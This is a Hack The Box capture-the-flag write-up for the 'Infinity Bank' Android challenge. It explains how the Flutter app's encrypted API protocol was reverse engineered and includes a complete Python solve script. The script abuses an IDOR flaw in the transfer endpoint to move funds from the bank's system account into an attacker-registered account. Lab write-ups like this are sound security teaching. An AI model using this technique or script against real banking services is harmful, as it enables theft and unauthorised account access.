---
type: challenge
platform: Hack The Box
category: "mobile"
difficulty: "hard"
status: Documents
date_started: 2026-05-23
date_completed: 2026-05-23
tags:
  - htb
  - challenge
---

# Infinity Bank

## Overview

**Category:** mobile
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-05-23

> [!note] Challenge Scenario
>
> > The Infinity Bank app tries to hide many things. I can get something out of it.
>
> A Flutter-based Android banking application (~29MB APK) with encrypted API communication. The goal is to reverse engineer the encrypted protocol and exploit the banking logic to capture the flag.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### APK Structure

The APK (`infinity-bank.apk`) is a **Flutter app** with the following key native libraries:

- `libapp.so` — Dart AOT-compiled application code (~5.3MB)
- `libflutter.so` — Flutter engine
- `librsa_bridge.so` — Go-compiled native library for RSA operations (from `fast_rsa` Flutter package)

Package name: `com.example.bank`. Server hostname found in strings: `infinity-bank.htb`.

### Blutter Decompilation

Standard tools (jadx) only reveal the Flutter wrapper — the actual Dart business logic is compiled into `libapp.so` as AOT snapshots. **Blutter** (https://github.com/worawit/blutter) was used to decompile the arm64-v8a variant (x86_64 not supported):

```bash
python3 blutter.py /path/to/lib/arm64-v8a /output
```

Dart version: 3.6.2. Key decompiled files:

| File                            | Purpose                                                     |
| ------------------------------- | ----------------------------------------------------------- |
| `package:bank/api_service.dart` | API communication — `_sendRequest()` method                 |
| `package:bank/helper.dart`      | `PinDecoder`, `EncryptionHelper`, `SignatureHelper`         |
| `package:bank/rsa.dart`         | RSA/AES encryption wrappers                                 |
| `package:bank/request.dart`     | `LoginRequest`, `RegisterRequest`, `TransferRequest` models |
| `package:bank/response.dart`    | Response models                                             |

### Encrypted API Protocol

The critical discovery from `api_service.dart::_sendRequest()`: the app sends crypto parameters in **HTTP headers**, NOT in the JSON body. This was the main blocker — without this knowledge, the server returns HTTP 400 for every request.

**Request format:**

```
POST /api/v1/<endpoint> HTTP/1.1
Content-Type: text/plain
Host: infinity-bank.htb
KEY: <RSA-OAEP-SHA256 encrypted base64-encoded AES-256 key>
IV: <RSA-OAEP-SHA256 encrypted base64-encoded AES IV>
SALT: <RSA-OAEP-SHA256 encrypted base64-encoded AES salt>
SIGNATURE: <SHA256 hex digest of plaintext JSON>
Authorization: Bearer <JWT>  (for authenticated requests)


<base64-encoded AES-CBC encrypted JSON body>
```

**Encryption chain:**

1. Generate random AES-256 key (32 bytes), IV (16 bytes), salt (16 bytes)
2. AES-CBC encrypt the JSON plaintext with PKCS7 padding
3. Base64-encode the ciphertext → request body
4. For each crypto param (key, IV, salt): base64-encode the raw bytes to a string, then RSA-OAEP encrypt that string (SHA256 hash, SHA256 MGF1), then base64-encode the RSA ciphertext → header value
5. SHA256 hex digest of the plaintext JSON → `SIGNATURE` header

The `fast_rsa` Go library's `encryptOAEP` function base64-encodes the input bytes **before** RSA encryption — this extra encoding layer was another subtle trap.

**Response** is AES-CBC encrypted with the same key/IV, base64-encoded.

### RSA Public Key

2048-bit RSA key (e=65537) extracted from `libapp.so`:

```
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApNd3nBo8D+otwWmrSr3X
M8zcqYJxVfX1205ZBaEqdGUwJL1WPKAQuCdJWs0KaGTdXzzO0NVjb4f2IHhl1VCc
AiqI4lszyIBIOVQ39lFDCTLjuV/1/6MEXVxesuwXpfEqqY4aGQpYcdLW5zV1nsqX
NyN1ZQ7QYirX9hp0CV6NY4Pifly3KJPGxMK725L75T06jZeuYkGntWVMGbh9EsJp
QEQsjhGWnmVHP35F9pzx4olnMOAL8PQOFQPhldtTiVrkTEUb8vRHOTa0gs2Ygkqs
WOkpz99XAI9hJgO3Qi/0xS2aDGXmuJQ7bskX6nZ7bI3ithVe89E993JfnHaHnvEu
hQIDAQAB
-----END PUBLIC KEY-----
```

### API Endpoints

| Endpoint                       | Method | Fields                                                                     | Notes                                             |
| ------------------------------ | ------ | -------------------------------------------------------------------------- | ------------------------------------------------- |
| `/api/v1/user/register`        | POST   | `device_id, email, first_name, last_name, middle_name, password, username` | Returns user object                               |
| `/api/v1/login`                | POST   | `email, password`                                                          | Returns JWT token + base64-encoded PIN            |
| `/api/v1/user/me`              | POST   | `{"token": JWT}` + Auth header                                             | Returns account details (account_number, balance) |
| `/api/v1/transaction/history`  | POST   | `{}` + Auth header                                                         | Returns transaction list                          |
| `/api/v1/transaction/transfer` | POST   | `amount, auth.token, from_account, to_account, remark` + Auth header       | **Vulnerable to IDOR**                            |

### PIN Decoding

From `helper.dart::PinDecoder::reverseXORBase64()`:

```python
pin = int.from_bytes(base64.b64decode(pin_b64), 'big') ^ 0xDEAD
```

The PIN changes on each login ("It's Kinda of OTP") — it's a dynamic value, not time-based.

### IDOR Vulnerability

The transfer endpoint accepts `from_account` and `to_account` as integers but **does NOT validate that `from_account` belongs to the authenticated user**. This is a classic Insecure Direct Object Reference (IDOR).

## Exploitation

### Step 1: Register and Login

```python
# Register
register_data = {
    "device_id": str(uuid.uuid4()),
    "email": "attacker@test.com",
    "first_name": "Test", "last_name": "User",
    "middle_name": "M", "password": "Password123!",
    "username": "attacker1"
}
result = make_request("user/register", register_data)

# Login
result = make_request("login", {"email": "attacker@test.com", "password": "Password123!"})
token = result["token"]
pin = int.from_bytes(base64.b64decode(result["pin"]), 'big') ^ 0xDEAD
```

### Step 2: Discover Account Details

```python
# Get our account info
result = make_request("user/me", {}, auth_token=token)
# → account_number: <our_number>, balance: 13.37

# Check transaction history — reveals the bank's system account
result = make_request("transaction/history", {}, auth_token=token)
# → Shows initial 13.37 bonus came from account 93478541
```

### Step 3: Exploit IDOR

Transfer a large amount FROM the bank's system account TO our account:

```python
result = make_request("transaction/transfer", {
    "amount": 1000000.0,
    "auth": {"token": token},
    "from_account": 93478541,   # Bank's system account — no ownership check!
    "to_account": our_account_number,
    "remark": "idor"
}, auth_token=token)
# → Flag appears in the remark field of the response!
```

### Full Solve Script

```python
#!/usr/bin/env python3
"""Infinity Bank — HTB Challenge Exploit (working version)"""

import requests, json, base64, os, hashlib, uuid, time
import urllib3
urllib3.disable_warnings()

from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

HOST = "TARGET_IP"
PORT = "TARGET_PORT"
BASE_URL = f"https://{HOST}:{PORT}/api/v1"

RSA_PUBLIC_KEY = b"""-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEApNd3nBo8D+otwWmrSr3X
M8zcqYJxVfX1205ZBaEqdGUwJL1WPKAQuCdJWs0KaGTdXzzO0NVjb4f2IHhl1VCc
AiqI4lszyIBIOVQ39lFDCTLjuV/1/6MEXVxesuwXpfEqqY4aGQpYcdLW5zV1nsqX
NyN1ZQ7QYirX9hp0CV6NY4Pifly3KJPGxMK725L75T06jZeuYkGntWVMGbh9EsJp
QEQsjhGWnmVHP35F9pzx4olnMOAL8PQOFQPhldtTiVrkTEUb8vRHOTa0gs2Ygkqs
WOkpz99XAI9hJgO3Qi/0xS2aDGXmuJQ7bskX6nZ7bI3ithVe89E993JfnHaHnvEu
hQIDAQAB
-----END PUBLIC KEY-----"""


pub_key = serialization.load_pem_public_key(RSA_PUBLIC_KEY)

def encrypt_rsa_oaep(data_str):
    """RSA-OAEP encrypt a string (SHA256 hash + SHA256 MGF1)"""
    if isinstance(data_str, str):
        data_str = data_str.encode()
    return base64.b64encode(
        pub_key.encrypt(data_str, padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(), label=None
        ))
    ).decode()

def pad_pkcs7(data, bs=16):
    pl = bs - (len(data) % bs)
    return data + bytes([pl] * pl)


def unpad_pkcs7(data):
    return data[:-data[-1]]

def make_request(endpoint, data_dict, auth_token=None):
    """Make encrypted request with crypto params in HTTP headers"""
    json_data = json.dumps(data_dict)
    aes_key, aes_iv, aes_salt = os.urandom(32), os.urandom(16), os.urandom(16)

    # AES-CBC encrypt the JSON body
    enc = Cipher(algorithms.AES(aes_key), modes.CBC(aes_iv)).encryptor()
    ct = enc.update(pad_pkcs7(json_data.encode())) + enc.finalize()

    # Crypto params go in HEADERS (key insight from blutter decompilation)
    # fast_rsa base64-encodes bytes BEFORE RSA encryption
    headers = {
        "Content-Type": "text/plain",
        "Host": "infinity-bank.htb",
        "KEY": encrypt_rsa_oaep(base64.b64encode(aes_key).decode()),
        "IV": encrypt_rsa_oaep(base64.b64encode(aes_iv).decode()),
        "SALT": encrypt_rsa_oaep(base64.b64encode(aes_salt).decode()),
        "SIGNATURE": hashlib.sha256(json_data.encode()).hexdigest()
    }
    if auth_token:
        headers["Authorization"] = f"Bearer {auth_token}"


    resp = requests.post(f"{BASE_URL}/{endpoint}",
                         data=base64.b64encode(ct).decode(),
                         headers=headers, verify=False)

    if resp.status_code == 200 and resp.text:
        dec = Cipher(algorithms.AES(aes_key), modes.CBC(aes_iv)).decryptor()
        decrypted = unpad_pkcs7(dec.update(base64.b64decode(resp.text)) + dec.finalize())
        return json.loads(decrypted.decode())
    print(f"[!] HTTP {resp.status_code}: {resp.text[:200] if resp.text else '(empty)'}")
    return None


# === EXPLOIT ===
print("[*] Step 1: Register")
email = f"pwn{int(time.time())}@test.com"
reg = make_request("user/register", {
    "device_id": str(uuid.uuid4()), "email": email,
    "first_name": "Test", "last_name": "User", "middle_name": "M",
    "password": "Password123!", "username": f"pwn{int(time.time())}"
})
print(f"[+] Registered: {reg}")

print("\n[*] Step 2: Login")
login = make_request("login", {"email": email, "password": "Password123!"})
token = login["token"]
pin = int.from_bytes(base64.b64decode(login["pin"]), 'big') ^ 0xDEAD
print(f"[+] Token: {token[:60]}...")
print(f"[+] PIN: {pin}")


print("\n[*] Step 3: Get account info")
me = make_request("user/me", {}, auth_token=token)
our_account = me["account_number"]
print(f"[+] Account: {our_account}, Balance: {me.get('balance')}")

print("\n[*] Step 4: Get transaction history (find bank account)")
history = make_request("transaction/history", {}, auth_token=token)
bank_account = 93478541  # System account from initial 13.37 bonus
print(f"[+] Bank system account: {bank_account}")

print("\n[*] Step 5: IDOR — transfer from bank account to ours")
result = make_request("transaction/transfer", {
    "amount": 1000000.0,
    "auth": {"token": token},
    "from_account": bank_account,
    "to_account": our_account,
    "remark": "idor"
}, auth_token=token)
print(f"[+] Transfer result: {result}")
# Flag is in the remark field of the response
```

> [!info] Tools Used
>
> - `python3`
> - `strings`
> - `jadx`
> - `cryptography`
> - `blutter`

## Flag

`HTB{...}`
